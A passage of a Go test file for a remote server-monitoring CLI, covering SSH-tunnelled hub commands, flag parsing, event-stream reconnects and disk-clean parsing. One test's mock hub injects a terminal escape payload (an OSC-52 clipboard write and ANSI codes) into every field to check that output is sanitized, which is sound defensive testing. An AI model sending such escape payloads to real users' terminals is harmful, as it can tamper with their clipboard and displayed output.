		return run([]string{"-H", "prod-hub", "ask", "edge-1", "why", "is", "disk", "full?"})
	})
	if err != nil || !strings.Contains(askOut, "Disk is healthy on edge-1.") {
		t.Fatalf("remote ask failed: err=%v out=%q", err, askOut)
	}

	for _, cmdArgs := range [][]string{
		{"-H", "prod-hub", "resolve", "inc-1"},
		{"-H", "prod-hub", "mute", "inc-1"},
		{"-H", "prod-hub", "scan"},
		{"-H", "prod-hub", "hunt"},
		{"-H", "prod-hub", "work", "45m"},
		{"-H", "prod-hub", "undo", "act-7"},
		{"-H", "prod-hub", "nodes"},
	} {
		if _, err := captureStdout(t, func() error { return run(cmdArgs) }); err != nil {
			t.Fatalf("run(%v) failed: %v", cmdArgs, err)
		}
	}

	hub.mu.Lock()
	if hub.scanCount != 1 || hub.huntCount != 1 || hub.cleanCount != 1 || hub.workMinutes != 45 {
		t.Fatalf("unexpected hub action counts: scan=%d hunt=%d clean=%d work=%d",
			hub.scanCount, hub.huntCount, hub.cleanCount, hub.workMinutes)
	}
	if hub.lastAskNode != "edge-1" || hub.lastAskPrompt != "why is disk full?" {
		t.Fatalf("ask args mismatch: node=%q prompt=%q", hub.lastAskNode, hub.lastAskPrompt)
	}
	if len(hub.resolvedIDs) != 2 || len(hub.mutedIDs) != 1 || len(hub.undoneIDs) != 1 {
		t.Fatalf("unexpected mutations: resolved=%v muted=%v undone=%v", hub.resolvedIDs, hub.mutedIDs, hub.undoneIDs)
	}
	hub.mu.Unlock()

	// 3. Test TUI Backend + HubManager adapter directly (Overview merge, TriggerClean, SSE Subscribe, SwitchHub cleanup).
	mgr := cli.NewRemoteHubManager(remotesPath, cli.DefaultRemoteDialOpts())
	defer func() { _ = mgr.Close() }()

	if hubs := mgr.ListHubs(); len(hubs) != 1 || hubs[0].Name != "prod-hub" || !hubs[0].Active {
		t.Fatalf("ListHubs = %+v", hubs)
	}

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	backend1, err := mgr.SwitchHub(ctx, "prod-hub")
	if err != nil {
		t.Fatalf("SwitchHub(prod-hub): %v", err)
	}
	snap, err := backend1.FetchOverview(ctx)
	if err != nil {
		t.Fatalf("FetchOverview: %v", err)
	}
	if snap.Hub.AuthLabel != "ssh-key ✓" || snap.Hub.Name != "prod-hub" || snap.Hub.Version != "v1.9.0" {
		t.Fatalf("unexpected HubMeta: %+v", snap.Hub)
	}
	if len(snap.Nodes) != 2 {
		t.Fatalf("expected 2 merged node rows (hub + edge-1), got %d: %+v", len(snap.Nodes), snap.Nodes)
	}
	if snap.Nodes[1].ID != "edge-1" || snap.Nodes[1].CPUPct != 33.0 || snap.Nodes[1].OpenIncidents != 1 || snap.Nodes[1].OpenKEV != 1 {
		t.Fatalf("expected merged edge-1 metrics/alerts/KEV, got %+v", snap.Nodes[1])
	}

	cleanRep, err := backend1.TriggerClean(ctx, "prod-hub")
	if err != nil || cleanRep.IncidentID != "inc-clean-99" || len(cleanRep.Candidates) != 1 {
		t.Fatalf("TriggerClean failed: err=%v rep=%+v", err, cleanRep)
	}

	cronJobs, err := backend1.ListCronJobs(ctx, "")
	if err != nil || len(cronJobs) != 2 {
		t.Fatalf("backend1.ListCronJobs(all) failed: err=%v jobs=%+v", err, cronJobs)
	}
	edgeCronJobs, err := backend1.ListCronJobs(ctx, "edge-1")
	if err != nil || len(edgeCronJobs) != 1 || !edgeCronJobs[0].Suspicious {
		t.Fatalf("backend1.ListCronJobs(edge-1) failed: err=%v jobs=%+v", err, edgeCronJobs)
	}

	subCtx, subCancel := context.WithCancel(ctx)
	ch, err := backend1.Subscribe(subCtx)
	if err != nil {
		t.Fatalf("Subscribe: %v", err)
	}
	select {
	case ev := <-ch:
		if ev.Type != "incident.created" || ev.NodeID != "edge-1" || ev.IncidentID != "inc-1" {
			t.Fatalf("unexpected SSE event: %+v", ev)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for SSE StreamUpdate")
	}
	subCancel()
	// Drain channel to confirm goroutine exits and closes ch cleanly.
	for range ch {
	}

	// Switching hubs must close previous client cleanly.
	backend2, err := mgr.SwitchHub(ctx, "prod-hub")
	if err != nil {
		t.Fatalf("second SwitchHub failed: %v", err)
	}
	if backend1.Connected() {
		t.Fatal("expected previous backend's SSH client to be closed after SwitchHub")
	}
	if !backend2.Connected() {
		t.Fatal("expected new backend to be connected")
	}
	if err := mgr.Close(); err != nil {
		t.Fatalf("mgr.Close: %v", err)
	}
	if backend2.Connected() {
		t.Fatal("expected active backend to be closed after mgr.Close()")
	}
}

func TestExtractGlobalFlagsEdgeCases(t *testing.T) {
	// 1. ask prompt containing -H and -c flags must NOT be stolen or rejected.
	cases := []struct {
		name     string
		args     []string
		wantCfg  string
		wantHub  string
		wantRest []string
	}{
		{
			name:     "ask_curl_dash_H",
			args:     []string{"ask", "why", "did", "curl", "-H", "Host: foo", "fail?"},
			wantRest: []string{"ask", "why", "did", "curl", "-H", "Host: foo", "fail?"},
		},
		{
			name:     "ask_bash_dash_c",
			args:     []string{"ask", "why", "did", "bash", "-c", "echo hi", "spike?"},
			wantRest: []string{"ask", "why", "did", "bash", "-c", "echo hi", "spike?"},
		},
		{
			name:     "ask_grep_dash_c_dash_i",
			args:     []string{"ask", "why", "did", "grep", "-c", "-i", "err", "fail?"},
			wantRest: []string{"ask", "why", "did", "grep", "-c", "-i", "err", "fail?"},
		},
		{
			name:     "ask_with_leading_hub_and_node",
			args:     []string{"-H", "prod", "ask", "--node", "edge-1", "why", "did", "curl", "-H", "X-Test: 1", "fail?"},
			wantHub:  "prod",
			wantRest: []string{"ask", "--node", "edge-1", "why", "did", "curl", "-H", "X-Test: 1", "fail?"},
		},
		{
			name:     "setup_preceded_by_hub_url",
			args:     []string{"--hub", "wss://hub.example.com:8443", "setup", "--token", "abc"},
			wantRest: []string{"setup", "--hub", "wss://hub.example.com:8443", "--token", "abc"},
		},
		{
			name:     "double_dash_stops_global_extraction",
			args:     []string{"ask", "--", "-H", "not-a-hub", "-c", "not-a-cfg"},
			wantRest: []string{"ask", "--", "-H", "not-a-hub", "-c", "not-a-cfg"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			cfg, hubFlag, _, _, rest, err := extractGlobalFlags(tc.args)
			if err != nil {
				t.Fatalf("extractGlobalFlags(%v) unexpected error: %v", tc.args, err)
			}
			if cfg != tc.wantCfg || hubFlag != tc.wantHub || !reflect.DeepEqual(rest, tc.wantRest) {
				t.Fatalf("got (cfg=%q, hub=%q, rest=%v), want (cfg=%q, hub=%q, rest=%v)",
					cfg, hubFlag, rest, tc.wantCfg, tc.wantHub, tc.wantRest)
			}
		})
	}
}

func TestTruncateUTF8MultiByteSafe(t *testing.T) {
	cyrillic := "Критическая ошибка безопасности на сервере"
	got := cli.Truncate(cyrillic, 12)
	if !utf8.ValidString(got) {
		t.Fatalf("Truncate produced invalid UTF-8: %q", got)
	}
	if len([]rune(got)) != 12 || !strings.HasSuffix(got, "...") {
		t.Fatalf("Truncate Cyrillic = %q (runes=%d), want 12 runes ending in ...", got, len([]rune(got)))
	}
}

func TestRunTUIRejectsNonTTYBeforeDialing(t *testing.T) {
	origTTY := cli.IsInteractiveTTYFn
	cli.IsInteractiveTTYFn = func() bool { return false }
	defer func() { cli.IsInteractiveTTYFn = origTTY }()

	// Point to an invalid remotes path so if RunTUI tried to load remotes or dial SSH,
	// we'd get a different error.
	t.Setenv(remote.EnvRemotesPath, filepath.Join(t.TempDir(), "remotes.yaml"))

	err := cliApp().RunTUI("nonexistent-hub", nil)
	if err == nil || !strings.Contains(err.Error(), "interactive terminal (TTY)") {
		t.Fatalf("expected non-TTY rejection before dialing, got: %v", err)
	}
}

func TestRemoteCLISanitizesANSIAndCleanJSONAlwaysEmits(t *testing.T) {
	// Spin up an adversarial mock Hub injecting OSC-52 / CSI ANSI sequences in every field
	// and returning a clean (non-resolvable) disk hygiene report.
	const escPayload = "\x1b]52;c;cHduZWQ=\x07\x1b[31mEVIL\x1b[0m"
	var streamStatus atomic.Int32
	streamStatus.Store(http.StatusInternalServerError)

	var streamCount atomic.Int32
	mux := http.NewServeMux()
	mux.HandleFunc("GET /api/overview", func(w http.ResponseWriter, _ *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"node_name": "hub-" + escPayload,
			"role":      "hub",
			"status":    "ok",
			"version":   "v1.0" + escPayload,
			"survival":  map[string]any{"cpu_pct": 5.0},
		})
	})
	mux.HandleFunc("GET /api/nodes", func(w http.ResponseWriter, _ *http.Request) {
		_ = json.NewEncoder(w).Encode([]map[string]any{
			{"id": "edge-1", "name": "edge-" + escPayload, "status": "online", "remote_addr": "10.0.0.2" + escPayload},
		})
	})
	mux.HandleFunc("GET /api/incidents", func(w http.ResponseWriter, _ *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.Incident{
			{ID: "inc-ansi", NodeID: "edge-1", Severity: core.SeverityHigh, Status: core.IncidentStatusOpen, Title: "Alert " + escPayload},
		})
	})
	mux.HandleFunc("POST /api/clean", func(w http.ResponseWriter, _ *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"ok": true,
			"incident": core.Incident{
				ID:         "inc-clean-noop",
				NodeID:     "edge-1",
				Summary:    "Disk clean " + escPayload,
				CanResolve: false,
			},
		})
	})
	mux.HandleFunc("POST /api/ask", func(w http.ResponseWriter, _ *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]string{
			"node_id": "edge-1",
			"answer":  "Answer " + escPayload,
		})
	})
	mux.HandleFunc("GET /api/stream", func(w http.ResponseWriter, r *http.Request) {
		n := streamCount.Add(1)
		code := int(streamStatus.Load())
		if code != http.StatusOK {
			http.Error(w, "stream unavailable", code)
			return
		}
		w.Header().Set("Content-Type", "text/event-stream")
		flusher, _ := w.(http.Flusher)
		fmt.Fprintf(w, "event: ready\ndata: {\"ok\":true}\n\n")
		if flusher != nil {
			flusher.Flush()
		}
		if n == 2 {
			// Emit a real event on stream #2, then drop connection to exercise reconnect!
			fmt.Fprintf(w, "event: incident.created\ndata: {\"type\":\"incident.created\",\"node_id\":\"edge-1\",\"incident_id\":\"inc-after-ready\"}\n\n")
			if flusher != nil {
				flusher.Flush()
			}
			return
		}
		fmt.Fprintf(w, "event: incident.updated\ndata: {\"type\":\"incident.updated\",\"node_id\":\"edge-1\",\"incident_id\":\"inc-reconnected\"}\n\n")
		if flusher != nil {
			flusher.Flush()
		}
		<-r.Context().Done()
	})

	apiSrv := httptest.NewServer(mux)
	defer apiSrv.Close()
	defer apiSrv.CloseClientConnections()

	// Start minimal SSH server forwarding direct-tcpip to apiSrv.
	sshSrv := startCustomMockSSHHub(t, apiSrv.URL, "tok-ansi")

	remotesPath := filepath.Join(t.TempDir(), "remotes.yaml")
	t.Setenv(remote.EnvRemotesPath, remotesPath)
	t.Setenv("NO_COLOR", "1")

	origDialOpts := cli.DefaultRemoteDialOpts
	origTTY := cli.IsInteractiveTTYFn
	cli.DefaultRemoteDialOpts = func() remote.DialOptions {
		return remote.DialOptions{
			KnownHostsPath:     sshSrv.knownHosts,
			DisableSSHAgent:    true,
			DisableDefaultKeys: true,
			Timeout:            5 * time.Second,
			KeepAliveInterval:  -1,
		}
	}
	cli.IsInteractiveTTYFn = func() bool { return false }
	defer func() {
		cli.DefaultRemoteDialOpts = origDialOpts
		cli.IsInteractiveTTYFn = origTTY
	}()

	// 1. Pair via connect and verify NO raw ESC escapes leak to stdout.
	target := fmt.Sprintf("ops@%s:%d", sshSrv.host, sshSrv.port)
	connectOut, err := captureStdout(t, func() error {
		return run([]string{"connect", target, "-i", sshSrv.keyPath, "--accept-new-hostkey", "--name", "hub-clean"})
	})
	if err != nil {
		t.Fatalf("connect failed: %v", err)
	}
	if strings.ContainsRune(connectOut, '\x1b') {
		t.Fatalf("raw ESC sequence leaked in connect output: %q", connectOut)
	}

	// 2. Verify incidents, status, ask strip ESC sequences completely.
	for _, cmd := range [][]string{
		{"-H", "hub-clean", "status"},
		{"-H", "hub-clean", "incidents"},
		{"-H", "hub-clean", "ask", "check", "health"},
	} {
		out, err := captureStdout(t, func() error { return run(cmd) })
		if err != nil {
			t.Fatalf("run(%v) failed: %v", cmd, err)
		}
		if strings.ContainsRune(out, '\x1b') {
			t.Fatalf("raw ESC leaked in run(%v): %q", cmd, out)
		}
	}

	// 3. clean --json --yes MUST emit valid JSON even when !CanResolve (nothing to clean).
	cleanJSON, err := captureStdout(t, func() error {
		return run([]string{"-H", "hub-clean", "clean", "--json", "--yes"})
	})
	if err != nil {
		t.Fatalf("clean --json --yes failed: %v", err)
	}
	var parsedClean map[string]any
	if err := json.Unmarshal([]byte(cleanJSON), &parsedClean); err != nil {
		t.Fatalf("clean --json --yes did not emit valid JSON: %v\nraw: %q", err, cleanJSON)
	}
	if parsedClean["executed"] != false {
		t.Fatalf("expected executed=false in clean --json --yes output, got: %+v", parsedClean)
	}

	// 4. Profile conflict check: pairing a DIFFERENT host with explicit --name hub-clean MUST fail!
	sshSrv2 := startCustomMockSSHHub(t, apiSrv.URL, "tok-ansi-2")
	target2 := fmt.Sprintf("ops@%s:%d", sshSrv2.host, sshSrv2.port)
	origDial := cli.DefaultRemoteDialOpts
	cli.DefaultRemoteDialOpts = func() remote.DialOptions {
		return remote.DialOptions{
			KnownHostsPath:     sshSrv2.knownHosts,
			DisableSSHAgent:    true,
			DisableDefaultKeys: true,
			Timeout:            5 * time.Second,
			KeepAliveInterval:  -1,
		}
	}
	err = run([]string{"connect", target2, "-i", sshSrv2.keyPath, "--accept-new-hostkey", "--name", "hub-clean"})
	if !errors.Is(err, remote.ErrProfileNameConflict) {
		t.Fatalf("expected ErrProfileNameConflict when explicit --name collides with different host, got: %v", err)
	}
	cli.DefaultRemoteDialOpts = origDial

	// 5. Subscribe fails closed (NO false LIVE) when /api/stream returns HTTP 500!
	mgr := cli.NewRemoteHubManager(remotesPath, cli.DefaultRemoteDialOpts())
	defer func() { _ = mgr.Close() }()
	backend, err := mgr.SwitchHub(context.Background(), "hub-clean")
	if err != nil {
		t.Fatalf("SwitchHub: %v", err)
	}
	rb := backend.(*cli.RemoteBackend)
	if _, err := rb.Subscribe(context.Background()); err == nil {
		t.Fatalf("expected Subscribe to return error on HTTP 500 (preventing false LIVE)")
	}

	// 6. Subscribe succeeds on HTTP 200 + ready, forwards real events, and reconnects after tunnel/stream drop!
	origBackoff := cli.RemoteStreamInitialBackoff
	cli.RemoteStreamInitialBackoff = 25 * time.Millisecond
	defer func() { cli.RemoteStreamInitialBackoff = origBackoff }()

	streamStatus.Store(http.StatusOK)
	subCtx, subCancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer subCancel()

	ch, err := rb.Subscribe(subCtx)
	if err != nil {
		t.Fatalf("Subscribe on HTTP 200 failed: %v", err)
	}

	// First real event (ready frame is not forwarded as an incident update).
	select {
	case ev := <-ch:
		if ev.IncidentID != "inc-after-ready" {
			t.Fatalf("first event = %+v, want inc-after-ready", ev)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for first SSE event")
	}

	// Force-close active SSH server connection to trigger tunnel drop + Client.Reconnect!
	sshSrv.dropActiveConns()

	select {
	case ev := <-ch:
		if ev.IncidentID != "inc-reconnected" {
			t.Fatalf("reconnected event = %+v, want inc-reconnected", ev)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for SSE event after SSH tunnel drop & Reconnect")
	}
	subCancel()
	for range ch {
	}
}

type customMockSSHHub struct {
	host       string
	port       int
	keyPath    string
	knownHosts string
	mu         sync.Mutex
	conns      []net.Conn
}

func (m *customMockSSHHub) dropActiveConns() {
	m.mu.Lock()
	conns := append([]net.Conn(nil), m.conns...)
	m.conns = nil
	m.mu.Unlock()
	for _, c := range conns {
		_ = c.Close()
	}
}

func startCustomMockSSHHub(t *testing.T, apiURL, token string) *customMockSSHHub {
	t.Helper()
	_, clientPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	clientSigner, err := ssh.NewSignerFromKey(clientPriv)
	if err != nil {
		t.Fatal(err)
	}
	clientBlock, err := ssh.MarshalPrivateKey(clientPriv, "test")
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	keyPath := filepath.Join(dir, "id_ed25519")
	if err := os.WriteFile(keyPath, pem.EncodeToMemory(clientBlock), 0o600); err != nil {
		t.Fatal(err)
	}

	_, hostPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	hostSigner, err := ssh.NewSignerFromKey(hostPriv)
	if err != nil {
		t.Fatal(err)
	}

	srvCfg := &ssh.ServerConfig{
		PublicKeyCallback: func(_ ssh.ConnMetadata, pub ssh.PublicKey) (*ssh.Permissions, error) {
			if string(pub.Marshal()) == string(clientSigner.PublicKey().Marshal()) {
				return &ssh.Permissions{}, nil
			}
			return nil, errors.New("unauthorized key")
		},
	}
	srvCfg.AddHostKey(hostSigner)

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = ln.Close() })

	host, portStr, _ := net.SplitHostPort(ln.Addr().String())
	port, _ := strconv.Atoi(portStr)
	m := &customMockSSHHub{
		host:       host,
		port:       port,
		keyPath:    keyPath,
		knownHosts: filepath.Join(dir, "known_hosts"),
	}

	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			m.mu.Lock()
			m.conns = append(m.conns, conn)
			m.mu.Unlock()
			go serveCustomSSHConn(conn, srvCfg, apiURL, token)
		}
	}()
	return m
}

func serveCustomSSHConn(conn net.Conn, cfg *ssh.ServerConfig, apiURL, token string) {
	defer conn.Close()
	sconn, chans, reqs, err := ssh.NewServerConn(conn, cfg)
	if err != nil {
		return
	}
	defer sconn.Close()
	go ssh.DiscardRequests(reqs)
	for newChan := range chans {
		switch newChan.ChannelType() {
		case "session":
			ch, requests, err := newChan.Accept()
			if err != nil {
				continue
			}
			go func(ch ssh.Channel, reqs <-chan *ssh.Request) {
				defer ch.Close()
				for req := range reqs {
					if req.Type != "exec" || len(req.Payload) < 4 {
						if req.WantReply {
							_ = req.Reply(false, nil)
						}
						continue
					}
					cmdLen := binary.BigEndian.Uint32(req.Payload[:4])
					cmd := ""
					if int(4+cmdLen) <= len(req.Payload) {
						cmd = string(req.Payload[4 : 4+cmdLen])
					}
					_ = req.Reply(true, nil)
					out := ""
					switch {
					case strings.Contains(cmd, "version"):
						out = "◎ vigil v1.0.0 (abc, 2026-12-24)\n"
					case strings.Contains(cmd, "token"):
						out = fmt.Sprintf("Web UI URL: %s\nAccess Token: %s\n", apiURL, token)
					}
					_, _ = io.WriteString(ch, out)
					var status [4]byte
					_, _ = ch.SendRequest("exit-status", false, status[:])
					return
				}
			}(ch, requests)
		case "direct-tcpip":
			var d struct {
				DestAddr string
				DestPort uint32
				OrigAddr string
				OrigPort uint32
			}
			if err := ssh.Unmarshal(newChan.ExtraData(), &d); err != nil {
				_ = newChan.Reject(ssh.ConnectionFailed, "bad payload")
				continue
			}
			targetConn, err := net.DialTimeout("tcp", net.JoinHostPort(d.DestAddr, strconv.Itoa(int(d.DestPort))), 5*time.Second)
			if err != nil {
				_ = newChan.Reject(ssh.ConnectionFailed, err.Error())
				continue
			}
			ch, requests, err := newChan.Accept()
			if err != nil {
				_ = targetConn.Close()
				continue
			}
			go ssh.DiscardRequests(requests)
			go func() {
				var wg sync.WaitGroup
				wg.Add(2)
				go func() {
					defer wg.Done()
					_, _ = io.Copy(targetConn, ch)
					if tc, ok := targetConn.(*net.TCPConn); ok {
						_ = tc.CloseWrite()
					}
				}()
				go func() {
					defer wg.Done()
					_, _ = io.Copy(ch, targetConn)
					_ = ch.CloseWrite()
				}()
				wg.Wait()
				_ = targetConn.Close()
				_ = ch.Close()
			}()
		default:
			_ = newChan.Reject(ssh.UnknownChannelType, "unsupported")
		}
	}
}

func TestV051_ParseCleanEvidenceSafeCacheTargetsPipeDedup(t *testing.T) {
	inc := &core.Incident{
		ID:         "inc-clean-pipe",
		NodeID:     "de-hub",
		CanResolve: true,
		Evidence: `{
			"safe_cache_targets": [
				"docker_builder_prune|docker:build_cache",
				"cache:legacy_entry"
			]
		}`,
	}

	rep := cli.ParseCleanEvidence(inc, "de-hub")
	if len(rep.Candidates) != 2 {
		t.Fatalf("expected 2 initial candidates, got %d: %+v", len(rep.Candidates), rep.Candidates)
	}
	if rep.Candidates[0].Category != "docker_builder_prune" || rep.Candidates[0].Target != "docker:build_cache" {
		t.Fatalf("pipe-delimited safe_cache_target parsed incorrectly: %+v", rep.Candidates[0])
	}
	if rep.Candidates[1].Category != "cache" || rep.Candidates[1].Target != "legacy_entry" {
		t.Fatalf("legacy colon-delimited safe_cache_target parsed incorrectly: %+v", rep.Candidates[1])
	}

	// Merging raw inspect_disk_usage output MUST update the existing docker_builder_prune row in place
	// rather than keeping a duplicate 0 MB ghost candidate.
	inspectOutput := `{
		"filesystem": {"mount": "/", "used_pct": 99.8, "free_bytes": 22020096},
		"candidates": [
			{
				"op": "docker_builder_prune",
				"target": "docker:build_cache",
				"size_bytes": 159383552,
				"safety": "safe_docker_cache",
				"description": "Unused Docker Buildx/builder cache (active containers and volumes untouched)."
			}
		],
		"reclaimable_total_bytes": 159383552
	}`
	cli.MergeCleanJSON(rep, inspectOutput)

	if len(rep.Candidates) != 2 {
		t.Fatalf("expected deduped 2 candidates after inspect merge (no ghost 0 MB duplicate), got %d: %+v", len(rep.Candidates), rep.Candidates)
	}
	if rep.Candidates[0].Category != "docker_builder_prune" || rep.Candidates[0].Target != "docker:build_cache" || rep.Candidates[0].ReclaimableMB < 150 {
		t.Fatalf("expected enriched ~152 MB docker_builder_prune candidate at idx 0, got %+v", rep.Candidates[0])
	}
	for i, c := range rep.Candidates {
		if c.Target == "build_cache" || strings.Contains(c.Category, "|") {
			t.Fatalf("unexpected ghost split candidate[%d]: %+v", i, c)
		}
	}
}

func TestV051_RemoteBackendResolveIncidentOpenReturnsError(t *testing.T) {
	const apiToken = "v051-resolve-outcome-token"

	mux := http.NewServeMux()
	mux.HandleFunc("POST /api/incidents/{id}/resolve", func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer "+apiToken {
			http.Error(w, `{"error":"unauthorized"}`, http.StatusUnauthorized)
			return
		}
		id := r.PathValue("id")
		switch id {
		case "inc-open-verify":
			_ = json.NewEncoder(w).Encode(core.Incident{
				ID:      id,
				Status:  core.IncidentStatusOpen,
				Summary: "Disk 99% full.\n[verification unconfirmed: protected data still uses 99%]",
			})
		case "inc-open-plain":
			_ = json.NewEncoder(w).Encode(core.Incident{
				ID:      id,
				Status:  core.IncidentStatusOpen,
				Summary: "Disk 99% full.",
			})
		default:
			_ = json.NewEncoder(w).Encode(core.Incident{
				ID:      id,
				Status:  core.IncidentStatusResolved,
				Summary: "Cleaned 152 MB.",
			})
		}
	})
	httpSrv := httptest.NewServer(mux)
	t.Cleanup(httpSrv.Close)

	_, clientPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	clientSigner, err := ssh.NewSignerFromKey(clientPriv)
	if err != nil {
		t.Fatal(err)
	}
	clientBlock, err := ssh.MarshalPrivateKey(clientPriv, "test-client")
	if err != nil {
		t.Fatal(err)
	}
	keyPath := filepath.Join(t.TempDir(), "id_ed25519")
	if err := os.WriteFile(keyPath, pem.EncodeToMemory(clientBlock), 0o600); err != nil {
		t.Fatal(err)
	}

	_, hostPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	hostSigner, err := ssh.NewSignerFromKey(hostPriv)
	if err != nil {
		t.Fatal(err)
	}
	sshCfg := &ssh.ServerConfig{
		PublicKeyCallback: func(_ ssh.ConnMetadata, key ssh.PublicKey) (*ssh.Permissions, error) {
			if bytes.Equal(key.Marshal(), clientSigner.PublicKey().Marshal()) {
				return &ssh.Permissions{}, nil
			}
			return nil, fmt.Errorf("unauthorized key")
		},
	}
	sshCfg.AddHostKey(hostSigner)

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	host, portStr, _ := net.SplitHostPort(ln.Addr().String())
	port, _ := strconv.Atoi(portStr)

	var wg sync.WaitGroup
	wg.Add(1)
	go func() {
		defer wg.Done()
		for {
			conn, aErr := ln.Accept()
			if aErr != nil {
				return
			}
			wg.Add(1)
			go func(c net.Conn) {
				defer wg.Done()
				handleMockSSHConn(c, sshCfg, httpSrv.URL, apiToken)
			}(conn)
		}
	}()
	t.Cleanup(func() {
		_ = ln.Close()
		wg.Wait()
	})

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()

	khPath := filepath.Join(t.TempDir(), "known_hosts")
	prof := remote.RemoteProfile{
		Name:         "test-hub",
		SSHUser:      "vigil",
		SSHHost:      host,
		SSHPort:      port,
		IdentityFile: keyPath,
		HostKeyFP:    ssh.FingerprintSHA256(hostSigner.PublicKey()),
		RemoteURL:    httpSrv.URL,
		TokenMode:    remote.TokenModeCached,
		AuthToken:    apiToken,
	}
	remoteCli, err := remote.NewClient(ctx, prof, remote.DialOptions{
		KnownHostsPath:     khPath,
		TrustHostKeyFn:     func(string, string, string) (bool, error) { return true, nil },
		DisableSSHAgent:    true,
		DisableDefaultKeys: true,
		Timeout:            5 * time.Second,
		KeepAliveInterval:  -1,
	})
	if err != nil {
		t.Fatalf("remote.Connect: %v", err)
	}
	defer remoteCli.Close()

	backend := cli.NewRemoteBackend(remoteCli)

	if _, err := backend.ResolveIncident(ctx, "inc-open-verify"); err == nil || !strings.Contains(err.Error(), "verification unconfirmed") {
		t.Fatalf("expected error with verification unconfirmed for still-open incident, got err=%v", err)
	}
	if _, err := backend.ResolveIncident(ctx, "inc-open-plain"); err == nil || !strings.Contains(err.Error(), "remained open") {
		t.Fatalf("expected error for still-open incident without bracketed note, got err=%v", err)
	}
	if out, err := backend.ResolveIncident(ctx, "inc-resolved"); err != nil || !strings.Contains(out, "resolved") {
		t.Fatalf("expected nil error for resolved incident, got out=%q err=%v", out, err)
	}
}
